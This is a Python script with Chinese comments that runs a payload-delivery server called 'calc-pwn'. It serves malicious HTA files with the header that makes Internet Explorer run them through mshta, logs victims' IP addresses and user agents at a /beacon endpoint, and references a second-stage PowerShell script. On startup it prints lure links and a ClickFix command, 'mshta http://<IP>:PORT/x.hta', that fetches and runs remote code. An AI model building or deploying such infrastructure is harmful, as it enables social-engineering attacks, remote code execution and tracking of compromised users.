#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
calc-pwn 落地面
---------------
1. 把 .hta 用 application/hta 发出去（IE 下直达 mshta 解析器）
2. /beacon 打点，终端实时看谁中招
3. /stage2.ps1 二阶段
用法: python server.py [端口]
"""
import http.server
import os
import sys
import urllib.parse

ROOT = os.path.dirname(os.path.abspath(__file__))
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8080

C = {"g": "\033[92m", "r": "\033[91m", "y": "\033[93m", "b": "\033[94m", "x": "\033[0m"}


class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *a, **kw):
        super().__init__(*a, directory=ROOT, **kw)

    # 静音默认日志，用自己的
    def log_message(self, fmt, *args):
        pass

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        q = urllib.parse.parse_qs(u.query)
        path = u.path.lower()

        # ---- 打点 ----
        if u.path == "/beacon":
            lane = q.get("lane", ["?"])[0]
            ua = self.headers.get("User-Agent", "-")
            print(f"{C['g']}[BEACON]{C['x']} lane={C['y']}{lane}{C['x']} "
                  f"ip={self.client_address[0]} ua={ua[:110]}", flush=True)
            self.send_response(204)
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            return

        # ---- HTA：关键头 ----
        if path.endswith(".hta"):
            fp = os.path.join(ROOT, u.path.lstrip("/").replace("/", os.sep))
            if not os.path.isfile(fp):
                print(f"{C['r']}[404]{C['x']} {u.path}", flush=True)
                self.send_error(404)
                return
            data = open(fp, "rb").read()
            self.send_response(200)
            self.send_header("Content-Type", "application/hta")   # ← 必须
            self.send_header("Content-Length", str(len(data)))
            self.send_header("Cache-Control", "no-store")
            if q.get("dl"):                                       # ?dl=1 走下载投放
                self.send_header("Content-Disposition", 'attachment; filename="x.hta"')
            self.end_headers()
            self.wfile.write(data)
            print(f"{C['b']}[HTA]{C['x']} 已投放 -> {self.client_address[0]} "
                  f"{'(download)' if q.get('dl') else '(inline)'}", flush=True)
            return

        print(f"{C['b']}[GET]{C['x']} {u.path} <- {self.client_address[0]}", flush=True)
        super().do_GET()


if __name__ == "__main__":
    http.server.ThreadingHTTPServer.allow_reuse_address = True
    with http.server.ThreadingHTTPServer(("0.0.0.0", PORT), Handler) as srv:
        print(f"{C['g']}calc-pwn{C['x']} 已起 :{PORT}  根目录 {ROOT}")
        print(f"  诱饵页    http://<你的IP>:{PORT}/")
        print(f"  HTA 直链  http://<你的IP>:{PORT}/x.hta")
        print(f"  ClickFix  mshta http://<你的IP>:{PORT}/x.hta")
        try:
            srv.serve_forever()
        except KeyboardInterrupt:
            print("\n bye")
